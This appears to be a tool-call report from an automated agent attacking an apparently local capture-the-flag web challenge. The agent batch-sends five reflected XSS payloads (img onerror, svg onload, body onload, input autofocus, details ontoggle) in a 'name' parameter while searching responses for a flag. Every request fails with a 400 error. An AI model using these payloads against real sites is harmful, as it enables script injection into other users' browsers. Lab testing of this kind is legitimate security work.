# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: xss_space_separator_bypass
- **Call ID**: 3EOUzjuzYLItSLj6v4Himv8JfBG

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32811
concurrent: 5
delay-seconds: 0
https: auto
keyword: flag
max-body-size: 4096
method: GET
paths: |-
    /page?name=<img src=x onerror=alert(XSS)>
    /page?name=<svg onload=alert(XSS)>
    /page?name=<body onload=alert(XSS)>
    /page?name=<input onfocus=alert(XSS) autofocus>
    /page?name=<details open ontoggle=alert(XSS)>
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=<img src=x onerror=alert(XSS)> -> Status: 0, Size: 0 bytes
[info] [4/5] /page?name=<input onfocus=alert(XSS) autofocus> -> Status: 0, Size: 0 bytes
[info] [5/5] /page?name=<details open ontoggle=alert(XSS)> -> Status: 0, Size: 0 bytes
[info] [3/5] /page?name=<body onload=alert(XSS)> -> Status: 0, Size: 0 bytes
[info] [2/5] /page?name=<svg onload=alert(XSS)> -> Status: 0, Size: 0 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1016977019.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=<img src=x onerror=alert(XSS)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;img src=x onerror=alert(XSS)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #4 ---
Path: /page?name=<input onfocus=alert(XSS) autofocus>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;input onfocus=alert(XSS) autofocus&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #5 ---
Path: /page?name=<details open ontoggle=alert(XSS)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;details open ontoggle=alert(XSS)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #3 ---
Path: /page?name=<body onload=alert(XSS)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;body onload=alert(XSS)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



--- Request #2 ---
Path: /page?name=<svg onload=alert(XSS)>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /page?name=&lt;svg onload=alert(XSS)&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>




[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=<img src=x onerror=alert(XSS)>          0        0         
[info] 4      /page?name=<input onfocus=alert(XSS) autofocus>    0        0         
[info] 5      /page?name=<details open ontoggle=alert(XSS)>      0        0         
[info] 3      /page?name=<body onload=alert(XSS)>                0        0         
[info] 2      /page?name=<svg onload=alert(XSS)>                 0        0         
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
